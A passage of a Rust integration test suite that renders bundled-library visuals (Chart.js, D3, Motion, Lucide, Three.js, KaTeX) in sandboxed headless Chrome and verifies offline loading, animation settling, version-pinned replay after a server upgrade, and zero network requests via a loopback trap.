          borderWidth: 0
        }]
      },
      options: {
        responsive: false,
        animation: { duration: 2500 },
        scales: { y: { beginAtZero: true, max: 100 } }
      }
    });
    const bar0 = chart.getDatasetMeta(0).data[0];
    const props = bar0.getProps(['y', 'base'], true);
    console.log('chart-bar0-height=' + Math.round(props.base - props.y));
  </script>
</body>
</html>"##;

    let prepared = shaman::visual_preview::prepare_preview_document(
        &shaman::visual_preview::PreviewInput::InlineHtml(chart_html.to_owned()),
        DEFAULT_VIEWPORT_WIDTH_PX,
        Err("no scope needed for bundled libraries"),
    )
    .expect("prepare bundled Chart.js document");
    assert!(
        prepared
            .html
            .contains(r#"src="libs/chart.js/chart.umd.min.js""#),
        "shorthand reference should be rewritten to canonical bundled asset key"
    );

    let rendered = runner
        .render(
            &PreviewRequest::single(
                prepared.html.clone(),
                DEFAULT_VIEWPORT_WIDTH_PX,
                PreviewAppearance::Light,
                prepared.assets.clone(),
            ),
            Duration::from_secs(20),
        )
        .await
        .expect("real sandboxed Chrome renders bundled Chart.js offline");
    let vp = &rendered.viewports[0];

    let expected_version = shaman::visual_preview::BundledLibraryCatalog::bundled()
        .library("chart.js")
        .expect("bundled Chart.js")
        .version
        .clone();
    assert!(
        vp.exceptions.is_empty(),
        "real bundled Chart.js chart must run without script exceptions: {:?}",
        vp.exceptions
    );
    assert!(
        vp.blocked_resources.is_empty() && vp.missing_resources.is_empty(),
        "real bundled Chart.js chart must load cleanly offline with zero blocked/missing resources: {:?}",
        (&vp.blocked_resources, &vp.missing_resources)
    );
    assert!(
        vp.console.iter().any(|entry| entry
            .text
            .contains(&format!("chart-version={expected_version}"))),
        "expected bundled Chart.js version {expected_version} in console: {:?}",
        vp.console
    );
    assert!(
        vp.readiness.chart_animation_suppressed,
        "expected real Chart.js entrance animation suppression to trigger"
    );

    // Verify Chart.js's own bar element reached full final height (>= 200 px),
    // and verify the actual rendered vertical pixel span of every bar in the PNG
    // (a mid-animation frame of a 2500 ms animation would only be a few pixels tall).
    let reported_bar0_height: u32 = vp
        .console
        .iter()
        .find_map(|entry| entry.text.strip_prefix("chart-bar0-height="))
        .and_then(|val| val.trim().parse().ok())
        .unwrap_or_else(|| panic!("missing chart-bar0-height in console: {:?}", vp.console));
    assert!(
        reported_bar0_height >= 200,
        "expected Chart.js bar 0 final height >= 200 px, got {reported_bar0_height} px"
    );

    let decoded = image::load_from_memory(&vp.png)
        .expect("decode real Chart.js PNG")
        .to_rgba8();
    let vertical_span = |predicate: fn([u8; 4]) -> bool| -> u32 {
        let mut min_y = u32::MAX;
        let mut max_y = 0u32;
        for (x, y, px) in decoded.enumerate_pixels() {
            // Exclude legend area at the very top of the chart (y < 60) and margins.
            if x >= 20 && y >= 55 && predicate(px.0) {
                min_y = min_y.min(y);
                max_y = max_y.max(y);
            }
        }
        if min_y <= max_y { max_y - min_y + 1 } else { 0 }
    };
    let crimson_height = vertical_span(|p| p[0] > 190 && p[1] < 60 && p[2] < 100);
    let blue_height = vertical_span(|p| p[2] > 190 && p[0] < 80 && p[1] < 130);
    let green_height = vertical_span(|p| p[1] > 140 && p[0] < 60 && p[2] < 100);
    assert!(
        crimson_height >= 180 && blue_height >= 160 && green_height >= 170,
        "expected full-height Chart.js bars rendered immediately with entrance animation \
         suppressed, got pixel heights crimson={crimson_height}, blue={blue_height}, \
         green={green_height}"
    );

    // 2. Unrequested library isolation: a document that did NOT request Chart.js
    //    cannot dynamically load `libs/chart.js/chart.umd.min.js`.
    let unrequested_html = r#"<!doctype html>
<html>
<body>
  <div id="status">pending</div>
  <script>
    const s = document.createElement('script');
    s.src = 'libs/chart.js/chart.umd.min.js';
    s.onload = () => console.log('UNREQUESTED-LOADED');
    s.onerror = () => console.log('unrequested-blocked:' + typeof window.Chart);
    document.body.appendChild(s);
  </script>
</body>
</html>"#;
    let unrequested_prepared = shaman::visual_preview::prepare_preview_document(
        &shaman::visual_preview::PreviewInput::InlineHtml(unrequested_html.to_owned()),
        DEFAULT_VIEWPORT_WIDTH_PX,
        Err("no scope"),
    )
    .expect("prepare unrequested script document");
    assert!(unrequested_prepared.assets.is_empty());

    let unrequested_res = runner
        .render(
            &PreviewRequest::single(
                unrequested_prepared.html,
                DEFAULT_VIEWPORT_WIDTH_PX,
                PreviewAppearance::Light,
                unrequested_prepared.assets,
            ),
            Duration::from_secs(20),
        )
        .await
        .expect("unrequested library probe renders");
    let unreq_vp = &unrequested_res.viewports[0];
    assert!(
        !unreq_vp.blocked_resources.is_empty(),
        "dynamically loading an unrequested bundled library must be blocked"
    );
    assert!(
        !unreq_vp
            .console
            .iter()
            .any(|e| e.text.contains("UNREQUESTED-LOADED")),
        "unrequested bundled library must never execute: {:?}",
        unreq_vp.console
    );

    // 3. Real-browser offline replay of a STORED published visual after a server
    //    library upgrade: publish under an older Chart.js catalog on Server v1,
    //    upgrade Server v2 to bundled Chart.js 4.6.3 on the same state dir, fetch
    //    the stored published document + pinned older-version library bytes from
    //    Server v2, and render THAT persisted visual offline in real Chrome.
    let older_chart_js = br##"
(function () {
  function OlderChart(ctx) {
    ctx.fillStyle = '#ea580c';
    ctx.fillRect(20, 20, 240, 80);
  }
  OlderChart.version = '4.0.0-pinned-older';
  OlderChart.defaults = { animation: { duration: 1000 } };
  OlderChart.register = function () {};
  window.Chart = OlderChart;
})();
"##
    .to_vec();
    let older_catalog = shaman::visual_preview::BundledLibraryCatalog::single_script_library(
        "chart.js",
        "Chart.js",
        "4.0.0-pinned-older",
        "chart.umd.min.js",
        older_chart_js.clone(),
        b"MIT License (older)".to_vec(),
    )
    .expect("build older Chart.js catalog");
    let older_html = r#"<!doctype html>
<html>
<body style="margin:0; padding:16px; background:#ffffff;">
  <canvas id="old" width="300" height="120"></canvas>
  <script src="shaman-lib://chart.js"></script>
  <script>
    console.log('replayed-version=' + window.Chart.version);
    new Chart(document.getElementById('old').getContext('2d'), { type: 'bar', data: {} });
  </script>
</body>
</html>"#;

    let state_dir = tempfile::tempdir().expect("smoke state dir");
    let workspace = tempfile::tempdir().expect("smoke workspace");
    let channel = "smoke-chartjs-upgrade-replay";

    let smoke_models = || {
        vec![shaman::protocol::ModelDescriptor {
            provider: shaman::protocol::ProviderId::new("claude"),
            id: shaman::protocol::ModelId::new("claude-sonnet-4-5"),
            display_name: "Claude Sonnet 4.5".to_owned(),
            description: String::new(),
            is_default: true,
            availability: shaman::protocol::ModelAvailability::Available,
            options: Vec::new(),
            details: Default::default(),
        }]
    };

    // Start Server v1 shipping `older_catalog` and backed by the real Chrome runner.
    let (claude_rt1, mut claude1) = crate::support::provider::ControlledProvider::with_provider(
        shaman::protocol::ProviderId::new("claude"),
        smoke_models(),
    );
    let timings1 = shaman::server::ServerTimings {
        visual_preview_runner: Some(shaman::server::SharedVisualPreviewRunner(Arc::new(
            runner.clone(),
        ))),
        visual_libraries: Some(older_catalog),
        ..Default::default()
    };
    let config1 = shaman::server::ServerConfig::new(state_dir.path(), channel)
        .expect("server v1 config")
        .with_home_dir(crate::support::own_home(state_dir.path()));
    let server1 = crate::support::enabled_server::spawn_with_source_control(
        config1,
        vec![claude_rt1],
        timings1,
        Arc::new(shaman::source_control::GitSourceControl::default()),
    )
    .await
    .expect("spawn server v1");
    let desc1 = server1.descriptor().clone();

    let selection = smoke_models()[0].default_agent_selection();
    let http = crate::support::loopback_client();
    let create_resp: shaman::protocol::SessionSnapshot = http
        .post(format!("{}/v1/sessions", desc1.base_url))
        .bearer_auth(&desc1.token)
        .json(&shaman::protocol::CreateSessionRequest {
            linked_issues: Vec::new(),
            linked_pull_requests: Vec::new(),
            session_id: None,
            preparation_id: None,
            agent_selection: Some(selection.clone()),
            execution_directory: shaman::protocol::ExecutionDirectory {
                path: workspace.path().to_owned(),
            },
            prompt: shaman::protocol::InitialPrompt {
                id: shaman::protocol::PromptId::new(),
                text: "Publish older Chart.js visual".to_owned(),
                references: Vec::new(),
                skill_invocations: Vec::new(),
                attachments: Vec::new(),
            },
            approval_posture: None,
        })
        .send()
        .await
        .expect("create smoke session")
        .json()
        .await
        .expect("parse smoke session");
    let session_id = create_resp.session.id;

    let start1 = tokio::time::timeout(crate::support::PROGRESS_DEADLINE, claude1.next_start())
        .await
        .expect("smoke session starts");
    let handoff1 = start1.broker().expect("broker handoff").clone();
    let mut prov1 = start1.succeed(shaman::protocol::AgentIdentity {
        agent: shaman::protocol::AgentId::new("claude-agent"),
        selection,
    });
    tokio::time::timeout(crate::support::PROGRESS_DEADLINE, prov1.next_turn())
        .await
        .expect("smoke turn starts")
        .succeed();

    let mut mcp1 = crate::support::broker::McpClient::handed(&handoff1);
    mcp1.initialize().await;
    let pv_res = mcp1
        .call_tool(
            shaman::protocol::PREVIEW_VISUAL_TOOL,
            serde_json::json!({ "html": older_html }),
        )
        .await;
    assert_ne!(
        pv_res["isError"],
        serde_json::json!(true),
        "preview on server v1 must succeed: {pv_res}"
    );
    let preview_id = pv_res["structuredContent"]["preview_id"]
        .as_str()
        .expect("preview_id")
        .to_owned();
    let pub_res = mcp1
        .call_tool(
            shaman::protocol::PUBLISH_VISUAL_TOOL,
            serde_json::json!({
                "preview_id": preview_id,
                "title": "Historical Chart",
                "description": "Published chart bound to older Chart.js before server upgrade.",
            }),
        )
        .await;
    let published: shaman::protocol::PublishVisualResult =
        serde_json::from_value(pub_res["structuredContent"].clone())
            .expect("parse PublishVisualResult");

    // Shut down Server v1 and start upgraded Server v2 shipping real Chart.js 4.6.3.
    server1.shutdown().await.expect("shut down server v1");

    let (claude_rt2, _claude2) = crate::support::provider::ControlledProvider::with_provider(
        shaman::protocol::ProviderId::new("claude"),
        smoke_models(),
    );
    // Uses default BundledLibraryCatalog::bundled() (Chart.js 4.6.3).
    let timings2 = shaman::server::ServerTimings {
        visual_preview_runner: Some(shaman::server::SharedVisualPreviewRunner(Arc::new(
            runner.clone(),
        ))),
        ..Default::default()
    };
    let config2 = shaman::server::ServerConfig::new(state_dir.path(), channel)
        .expect("server v2 config")
        .with_home_dir(crate::support::own_home(state_dir.path()));
    let server2 = crate::support::enabled_server::spawn_with_source_control(
        config2,
        vec![claude_rt2],
        timings2,
        Arc::new(shaman::source_control::GitSourceControl::default()),
    )
    .await
    .expect("spawn upgraded server v2");

    // Fetch stored published summary, document HTML, and pinned older-version asset bytes
    // from upgraded Server v2 via SessionCommands.
    let client_cfg = shaman_managed_client::ManagedClientConfig::new(state_dir.path(), channel)
        .expect("managed client config");
    let shaman_managed_client::Attachment::Attached(attached, _) =
        shaman_managed_client::ManagedClient::attach_if_running(client_cfg)
            .await
            .expect("attach to upgraded server v2")
    else {
        panic!("expected upgraded server v2 to attach");
    };
    let commands = attached.session_commands();
    let stored_summary = commands
        .fetch_visual_summary(session_id, &published.visual_id)
        .await
        .expect("fetch stored visual summary after upgrade");
    let (_doc_mime, stored_doc_bytes) = commands
        .fetch_visual_document(session_id, &published.visual_id)
        .await
        .expect("fetch stored published document after upgrade");
    let stored_doc_html = String::from_utf8(stored_doc_bytes).expect("stored HTML is UTF-8");

    let mut replayed_assets = Vec::new();
    for binding in &stored_summary.assets {
        let (mime, bytes) = commands
            .fetch_visual_asset(session_id, &published.visual_id, &binding.content_hash)
            .await
            .expect("fetch stored bound asset after upgrade");
        let kind = if binding.key.ends_with("LICENSE.md") {
            shaman::visual_preview::CapturedAssetKind::BundledLibraryLicense
        } else {
            shaman::visual_preview::CapturedAssetKind::BundledLibraryRuntime
        };
        replayed_assets.push(shaman::visual_preview::CapturedVisualAsset {
            key: binding.key.clone(),
            content_hash: binding.content_hash.clone(),
            mime_type: mime,
            bytes: bytes::Bytes::from(bytes),
            kind,
        });
    }
    assert!(
        replayed_assets.iter().any(|asset| {
            asset.key == "libs/chart.js/chart.umd.min.js"
                && asset.bytes.as_ref() == older_chart_js.as_slice()
        }),
        "upgraded server must serve the exact older Chart.js asset bytes bound at publication"
    );

    // Replay the STORED document + STORED bound assets directly offline in real Chrome.
    let replay_res = runner
        .render(
            &PreviewRequest::single(
                stored_doc_html,
                DEFAULT_VIEWPORT_WIDTH_PX,
                PreviewAppearance::Light,
                replayed_assets,
            ),
            Duration::from_secs(20),
        )
        .await
        .expect("offline replay of stored older Chart.js visual renders in real Chrome");
    let replay_vp = &replay_res.viewports[0];
    assert!(
        replay_vp.exceptions.is_empty()
            && replay_vp.blocked_resources.is_empty()
            && replay_vp.missing_resources.is_empty(),
        "offline replay must succeed cleanly: {:?}",
        (
            &replay_vp.exceptions,
            &replay_vp.blocked_resources,
            &replay_vp.missing_resources
        )
    );
    assert!(
        replay_vp
            .console
            .iter()
            .any(|e| e.text.contains("replayed-version=4.0.0-pinned-older")),
        "expected older pinned version during real-browser replay after upgrade: {:?}",
        replay_vp.console
    );
    let replay_img = image::load_from_memory(&replay_vp.png)
        .expect("decode replayed PNG")
        .to_rgba8();
    assert!(
        replay_img
            .pixels()
            .any(|p| p.0[0] > 200 && p.0[1] > 60 && p.0[1] < 130 && p.0[2] < 40),
        "expected orange pixels drawn by stored older pinned Chart.js version"
    );

    server2.shutdown().await.expect("shut down server v2");

    trap_task.abort();
    assert_eq!(
        trap_hits.load(Ordering::SeqCst),
        0,
        "bundled Chart.js preview and offline replay must make zero network requests"
    );
}

#[tokio::test]
#[ignore = "uses real sandboxed Chrome Headless Shell to verify offline Motion, D3, Lucide, Three.js (ES modules + WebGL fallback), and KaTeX (CSS + WOFF2 fonts) through preview and stored offline replay; set SHAMAN_PREVIEW_BROWSER_SMOKE=1"]
async fn real_browser_renders_motion_d3_lucide_three_and_katex_offline_and_replays_published_bindings()
 {
    if !gate_enabled() {
        eprintln!("skipping bundled libraries smoke test: set {GATE}=1 to run");
        return;
    }

    let (_temp_dir, manager) = ensure_real_browser().await;
    let runner = RealVisualPreviewRunner::new(manager);
    let catalog = shaman::visual_preview::BundledLibraryCatalog::bundled();

    // Live loopback HTTP trap to guarantee zero outbound network traffic.
    let trap_hits = Arc::new(AtomicUsize::new(0));
    let trap_hits_route = Arc::clone(&trap_hits);
    let trap_app = Router::new().fallback(any(move || {
        let hits = Arc::clone(&trap_hits_route);
        async move {
            hits.fetch_add(1, Ordering::SeqCst);
            "EXFILTRATED"
        }
    }));
    let trap_listener = tokio::net::TcpListener::bind("127.0.0.1:0")
        .await
        .expect("bind trap listener");
    let trap_task = tokio::spawn(async move { axum::serve(trap_listener, trap_app).await });

    // 1. Motion for JavaScript: finite entrance settles at full opacity AND continuous
    //    infinite rotation settles cleanly into a useful animated still.
    let motion_html = r##"<!doctype html>
<html>
<head>
<style>
  body { margin: 0; padding: 24px; background: #0f172a; color: #f8fafc; font-family: sans-serif; }
  .row { display: flex; gap: 24px; align-items: center; }
  #entrance { width: 220px; height: 90px; background: #e11d48; opacity: 0; border-radius: 10px; }
  #spinner { width: 72px; height: 72px; background: #38bdf8; border-radius: 12px; }
</style>
</head>
<body>
  <div class="row">
    <div id="entrance">Entered</div>
    <div id="spinner">Loop</div>
  </div>
  <script src="shaman-lib://motion"></script>
  <script>
    console.log('motion-animate=' + typeof window.Motion?.animate);
    window.Motion.animate('#entrance', { opacity: [0, 1], x: [0, 32] }, { duration: 0.7 });
    window.Motion.animate('#spinner', { rotate: [0, 360] }, { duration: 1.2, repeat: Infinity, ease: 'linear' });
  </script>
</body>
</html>"##;
    let motion_prepared = shaman::visual_preview::prepare_preview_document(
        &shaman::visual_preview::PreviewInput::InlineHtml(motion_html.to_owned()),
        DEFAULT_VIEWPORT_WIDTH_PX,
        Err("no scope"),
    )
    .expect("prepare Motion document");
    let motion_res = runner
        .render(
            &PreviewRequest::single(
                motion_prepared.html,
                DEFAULT_VIEWPORT_WIDTH_PX,
                PreviewAppearance::Dark,
                motion_prepared.assets,
            ),
            Duration::from_secs(20),
        )
        .await
        .expect("Motion document renders offline");
    let motion_vp = &motion_res.viewports[0];
    assert!(
        motion_vp.exceptions.is_empty()
            && motion_vp.blocked_resources.is_empty()
            && motion_vp.missing_resources.is_empty(),
        "Motion visual must render cleanly offline: {:?}",
        (
            &motion_vp.exceptions,
            &motion_vp.blocked_resources,
            &motion_vp.missing_resources
        )
    );
    assert!(
        motion_vp
            .console
            .iter()
            .any(|e| e.text.contains("motion-animate=function")),
        "expected Motion.animate function in console: {:?}",
        motion_vp.console
    );
    assert_eq!(
        motion_vp.readiness.kind,
        PreviewReadinessKind::ContinuousAnimation,
        "continuous Motion animation should settle cleanly as ContinuousAnimation"
    );
    let motion_img = image::load_from_memory(&motion_vp.png)
        .expect("decode Motion PNG")
        .to_rgba8();
    assert!(
        motion_img
            .pixels()
            .any(|p| p.0[0] > 190 && p.0[1] < 60 && p.0[2] < 100),
        "expected visible crimson entrance card pixels after Motion animation settle"
    );
    assert!(
        motion_img
            .pixels()
            .any(|p| p.0[0] < 90 && p.0[1] > 150 && p.0[2] > 200),
        "expected visible sky-blue rotating tile pixels in Motion animated still"
    );

    // 2. D3: custom data-driven SVG chart built offline with bundled D3.
    let d3_html = r##"<!doctype html>
<html>
<body style="margin:0; padding:20px; background:#ffffff;">
  <div id="chart"></div>
  <script src="shaman-lib://d3"></script>
  <script>
    console.log('d3-version=' + d3.version);
    const data = [
      { label: 'Q1', value: 40, color: '#2563eb' },
      { label: 'Q2', value: 85, color: '#16a34a' },
      { label: 'Q3', value: 65, color: '#ea580c' },
    ];
    const svg = d3.select('#chart').append('svg').attr('width', 420).attr('height', 180);
    const x = d3.scaleBand().domain(data.map(d => d.label)).range([30, 390]).padding(0.2);
    const y = d3.scaleLinear().domain([0, 100]).range([150, 20]);
    svg.selectAll('rect')
      .data(data)
      .join('rect')
      .attr('x', d => x(d.label))
      .attr('y', d => y(d.value))
      .attr('width', x.bandwidth())
      .attr('height', d => 150 - y(d.value))
      .attr('fill', d => d.color);
    console.log('d3-bars=' + svg.selectAll('rect').size());
  </script>
</body>
</html>"##;
    let d3_prepared = shaman::visual_preview::prepare_preview_document(
        &shaman::visual_preview::PreviewInput::InlineHtml(d3_html.to_owned()),
        DEFAULT_VIEWPORT_WIDTH_PX,
        Err("no scope"),
    )
    .expect("prepare D3 document");
    let d3_res = runner
        .render(
            &PreviewRequest::single(
                d3_prepared.html,
                DEFAULT_VIEWPORT_WIDTH_PX,
                PreviewAppearance::Light,
                d3_prepared.assets,
            ),
            Duration::from_secs(20),
        )
        .await
        .expect("D3 document renders offline");
    let d3_vp = &d3_res.viewports[0];
    let expected_d3_version = &catalog.library("d3").expect("bundled D3").version;
    assert!(
        d3_vp.exceptions.is_empty()
            && d3_vp.blocked_resources.is_empty()
            && d3_vp.missing_resources.is_empty(),
        "D3 visual must render cleanly offline: {:?}",
        (
            &d3_vp.exceptions,
            &d3_vp.blocked_resources,
            &d3_vp.missing_resources
        )
    );
    assert!(
        d3_vp.console.iter().any(|e| e
            .text
            .contains(&format!("d3-version={expected_d3_version}")))
            && d3_vp.console.iter().any(|e| e.text.contains("d3-bars=3")),
        "expected D3 version and rendered bar count in console: {:?}",
        d3_vp.console
    );
    let d3_img = image::load_from_memory(&d3_vp.png)
        .expect("decode D3 PNG")
        .to_rgba8();
    assert!(
        d3_img
            .pixels()
            .any(|p| p.0[0] < 70 && p.0[1] < 130 && p.0[2] > 200)
            && d3_img
                .pixels()
                .any(|p| p.0[0] < 60 && p.0[1] > 140 && p.0[2] < 100),
        "expected rendered D3 blue and green SVG bar pixels"
    );

    // 3. Lucide: replaces data-lucide placeholders with inline SVG icons offline.
    let lucide_html = r##"<!doctype html>
<html>
<body style="margin:0; padding:24px; background:#ffffff; display:flex; gap:20px;">
  <i data-lucide="activity" style="width:64px; height:64px; color:#dc2626;"></i>
  <i data-lucide="cpu" style="width:64px; height:64px; color:#2563eb;"></i>
  <i data-lucide="sparkles" style="width:64px; height:64px; color:#16a34a;"></i>
  <script src="shaman-lib://lucide"></script>
  <script>
    lucide.createIcons();
    const svgs = document.querySelectorAll('svg.lucide');
    console.log('lucide-svgs=' + svgs.length);
  </script>
</body>
</html>"##;
    let lucide_prepared = shaman::visual_preview::prepare_preview_document(
        &shaman::visual_preview::PreviewInput::InlineHtml(lucide_html.to_owned()),
        DEFAULT_VIEWPORT_WIDTH_PX,
        Err("no scope"),
    )
    .expect("prepare Lucide document");
    let lucide_res = runner
        .render(
            &PreviewRequest::single(
                lucide_prepared.html,
                DEFAULT_VIEWPORT_WIDTH_PX,
                PreviewAppearance::Light,
                lucide_prepared.assets,
            ),
            Duration::from_secs(20),
        )
        .await
        .expect("Lucide document renders offline");
    let lucide_vp = &lucide_res.viewports[0];
    assert!(
        lucide_vp.exceptions.is_empty()
            && lucide_vp.blocked_resources.is_empty()
            && lucide_vp.missing_resources.is_empty(),
        "Lucide visual must render cleanly offline: {:?}",
        (
            &lucide_vp.exceptions,
            &lucide_vp.blocked_resources,
            &lucide_vp.missing_resources
        )
    );
    assert!(
        lucide_vp
            .console
            .iter()
            .any(|e| e.text.contains("lucide-svgs=3")),
        "expected 3 rendered Lucide SVG icons: {:?}",
        lucide_vp.console
    );
    let lucide_img = image::load_from_memory(&lucide_vp.png)
        .expect("decode Lucide PNG")
        .to_rgba8();
    assert!(
        lucide_img
            .pixels()
            .any(|p| p.0[0] > 180 && p.0[1] < 80 && p.0[2] < 80),
        "expected crimson Lucide icon stroke pixels in PNG"
    );

    // 4a. Three.js (UN-STUBBED): real `new THREE.WebGLRenderer(...)` attempt in Chrome
    //     Headless Shell without modifying `getContext`, falling back gracefully to 2D canvas
    //     projection if WebGL is unavailable under `--disable-gpu`.
    let make_three_html = |force_no_webgl: bool| -> String {
        let stub = if force_no_webgl {
            r#"<script>
    const origGetContext = HTMLCanvasElement.prototype.getContext;
    HTMLCanvasElement.prototype.getContext = function(kind, attrs) {
      if (kind === 'webgl' || kind === 'webgl2' || kind === 'experimental-webgl') {
        return null;
      }
      return origGetContext.call(this, kind, attrs);
    };
  </script>"#
        } else {
            ""
        };
        format!(
            r##"<!doctype html>
<html>
<body style="margin:0; padding:20px; background:#0f172a; color:#f8fafc; font-family:sans-serif;">
  <canvas id="viewport" width="420" height="240" style="display:block; border-radius:8px;"></canvas>
  <div id="caption" style="margin-top:8px; font-size:13px;"></div>
  {stub}
  <script type="importmap">
  {{
    "imports": {{
      "three": "shaman-lib://three",
      "three/addons/": "./libs/three/addons/"
    }}
  }}
  </script>
  <script type="module">
    import * as THREE from 'three';
    import {{ OrbitControls }} from 'three/addons/controls/OrbitControls.js';

    const canvas = document.getElementById('viewport');
    const scene = new THREE.Scene();
    scene.background = new THREE.Color(0x1e293b);
    const camera = new THREE.PerspectiveCamera(45, canvas.width / canvas.height, 0.1, 100);
    camera.position.set(2.4, 1.8, 3.2);
    camera.lookAt(0, 0, 0);
    camera.updateMatrixWorld();

    const controls = new OrbitControls(camera, canvas);
    controls.update();

    const geom = new THREE.BoxGeometry(1.5, 1.5, 1.5);
    const mesh = new THREE.Mesh(geom, new THREE.MeshBasicMaterial({{ color: 0x38bdf8 }}));
    mesh.rotation.set(0.4, 0.6, 0);
    mesh.updateMatrixWorld();
    scene.add(mesh);

    let mode = 'webgl';
    try {{
      const renderer = new THREE.WebGLRenderer({{ canvas, antialias: true }});
      renderer.setSize(canvas.width, canvas.height, false);
      renderer.render(scene, camera);
      document.getElementById('caption').textContent = '3D WebGL scene';
    }} catch (_) {{
      mode = 'canvas2d-fallback';
      const ctx = canvas.getContext('2d');
      ctx.fillStyle = '#1e293b';
      ctx.fillRect(0, 0, canvas.width, canvas.height);

      // Project the real Three.js BoxGeometry vertices using Three.js camera matrices.
      const pos = geom.attributes.position;
      const idx = geom.index;
      const project = (i) => {{
        const v = new THREE.Vector3().fromBufferAttribute(pos, i).applyMatrix4(mesh.matrixWorld).project(camera);
        return [(v.x * 0.5 + 0.5) * canvas.width, (-v.y * 0.5 + 0.5) * canvas.height];
      }};
      ctx.fillStyle = '#38bdf8';
      ctx.strokeStyle = '#f8fafc';
      ctx.lineWidth = 2;
      for (let t = 0; t < idx.count; t += 3) {{
        const a = project(idx.getX(t));
        const b = project(idx.getX(t + 1));
        const c = project(idx.getX(t + 2));
        ctx.beginPath();
        ctx.moveTo(a[0], a[1]);
        ctx.lineTo(b[0], b[1]);
        ctx.lineTo(c[0], c[1]);
        ctx.closePath();
        ctx.fill();
        ctx.stroke();
      }}
      document.getElementById('caption').textContent = '3D preview fallback (WebGL unavailable)';
    }}

    console.log('three-revision=' + THREE.REVISION);
    console.log('orbit-loaded=' + (typeof OrbitControls === 'function'));
    console.log('three-mode=' + mode);
  </script>
</body>
</html>"##
        )
    };

    let three_real_prepared = shaman::visual_preview::prepare_preview_document(
        &shaman::visual_preview::PreviewInput::InlineHtml(make_three_html(false)),
        DEFAULT_VIEWPORT_WIDTH_PX,
        Err("no scope"),
    )
    .expect("prepare un-stubbed Three.js ES module document");
    let three_real_res = runner
        .render(
            &PreviewRequest::single(
                three_real_prepared.html,
                DEFAULT_VIEWPORT_WIDTH_PX,
                PreviewAppearance::Dark,
                three_real_prepared.assets,
            ),
            Duration::from_secs(20),
        )
        .await
        .expect("un-stubbed Three.js document renders offline cleanly");
    let three_real_vp = &three_real_res.viewports[0];
    assert!(
        three_real_vp.exceptions.is_empty()
            && three_real_vp.blocked_resources.is_empty()
            && three_real_vp.missing_resources.is_empty(),
        "un-stubbed Three.js visual must render cleanly offline without exceptions or blocked modules: {:?}",
        (
            &three_real_vp.exceptions,
            &three_real_vp.blocked_resources,
            &three_real_vp.missing_resources
        )
    );
    assert!(
        three_real_vp
            .console
            .iter()
            .any(|e| e.text.starts_with("three-revision="))
            && three_real_vp
                .console
                .iter()
                .any(|e| e.text.contains("orbit-loaded=true"))
            && three_real_vp.console.iter().any(|e| {
                e.text.contains("three-mode=webgl")
                    || e.text.contains("three-mode=canvas2d-fallback")
            }),
        "expected Three.js revision, OrbitControls, and real or fallback renderer mode in console: {:?}",
        three_real_vp.console
    );
    let three_real_img = image::load_from_memory(&three_real_vp.png)
        .expect("decode un-stubbed Three.js PNG")
        .to_rgba8();
    assert!(
        three_real_img
            .pixels()
            .any(|p| p.0[0] < 90 && p.0[1] > 150 && p.0[2] > 200),
        "expected sky-blue 3D cube pixels in un-stubbed Three.js PNG"
    );

    // 4b. Three.js (explicitly forced WebGL-unavailable): guarantees the 2D canvas fallback
    //     path is always verified even on hosts where Chromium provides software WebGL.
    let three_prepared = shaman::visual_preview::prepare_preview_document(
        &shaman::visual_preview::PreviewInput::InlineHtml(make_three_html(true)),
        DEFAULT_VIEWPORT_WIDTH_PX,
        Err("no scope"),
    )
    .expect("prepare forced-fallback Three.js ES module document");
    let three_res = runner
        .render(
            &PreviewRequest::single(
                three_prepared.html,
                DEFAULT_VIEWPORT_WIDTH_PX,
                PreviewAppearance::Dark,
                three_prepared.assets,
            ),
            Duration::from_secs(20),
        )
        .await
        .expect("forced-fallback Three.js document renders offline");
    let three_vp = &three_res.viewports[0];
    assert!(
        three_vp.exceptions.is_empty()
            && three_vp.blocked_resources.is_empty()
            && three_vp.missing_resources.is_empty(),
        "forced-fallback Three.js visual must render cleanly offline: {:?}",
        (
            &three_vp.exceptions,
            &three_vp.blocked_resources,
            &three_vp.missing_resources
        )
    );
    assert!(
        three_vp
            .console
            .iter()
            .any(|e| e.text.contains("three-mode=canvas2d-fallback")),
        "expected canvas2d-fallback when WebGL is forced unavailable: {:?}",
        three_vp.console
    );
    let three_img = image::load_from_memory(&three_vp.png)
        .expect("decode Three.js fallback PNG")
        .to_rgba8();
    assert!(
        three_img
            .pixels()
            .any(|p| p.0[0] < 90 && p.0[1] > 150 && p.0[2] > 200),
        "expected projected sky-blue 3D cube pixels in WebGL-unavailable fallback PNG"
    );

    // 5. KaTeX: bundled stylesheet + 20 WOFF2 fonts + ES module auto-render (pulling katex.mjs),
    //    verifying real KaTeX font faces load offline with zero missing/blocked font requests.
    let katex_html = r##"<!doctype html>
<html>
<head>
  <link rel="stylesheet" href="shaman-lib://katex/katex.min.css">
  <style>
    body { margin: 0; padding: 24px; background: #ffffff; color: #0f172a; font-size: 24px; }
  </style>
</head>
<body>
  <div id="math">
    $$\int_{-\infty}^{\infty} e^{-x^2}\,dx = \sqrt{\pi}, \quad \sum_{n=1}^{\infty} \frac{1}{n^2} = \frac{\pi^2}{6}, \quad x \in \mathbb{R}^n$$
  </div>
  <script type="module">
    import renderMathInElement from 'shaman-lib://katex/contrib/auto-render.mjs';
    renderMathInElement(document.getElementById('math'));
    await document.fonts.ready;
    const loadedKatexFonts = Array.from(document.fonts)
      .filter(f => f.status === 'loaded' && f.family.startsWith('KaTeX_'))
      .map(f => f.family);
    console.log('katex-loaded-fonts=' + Array.from(new Set(loadedKatexFonts)).sort().join(','));
    console.log('katex-rendered=' + document.querySelectorAll('.katex-display').length);
    window.shaman.ready();
  </script>
</body>
</html>"##;
    let katex_prepared = shaman::visual_preview::prepare_preview_document(
        &shaman::visual_preview::PreviewInput::InlineHtml(katex_html.to_owned()),
        DEFAULT_VIEWPORT_WIDTH_PX,
        Err("no scope"),
    )
    .expect("prepare KaTeX document");
    let katex_res = runner
        .render(
            &PreviewRequest::single(
                katex_prepared.html.clone(),
                DEFAULT_VIEWPORT_WIDTH_PX,
                PreviewAppearance::Light,
                katex_prepared.assets.clone(),
            ),
            Duration::from_secs(20),
        )
        .await
        .expect("KaTeX document renders offline");
    let katex_vp = &katex_res.viewports[0];
    assert!(
        katex_vp.exceptions.is_empty()
            && katex_vp.blocked_resources.is_empty()
            && katex_vp.missing_resources.is_empty(),
        "KaTeX visual must load CSS, ESM, and WOFF2 fonts cleanly offline: {:?}",
        (
            &katex_vp.exceptions,
            &katex_vp.blocked_resources,
            &katex_vp.missing_resources
        )
    );
    assert!(
        katex_vp
            .console
            .iter()
            .any(|e| e.text.contains("katex-rendered=1")),
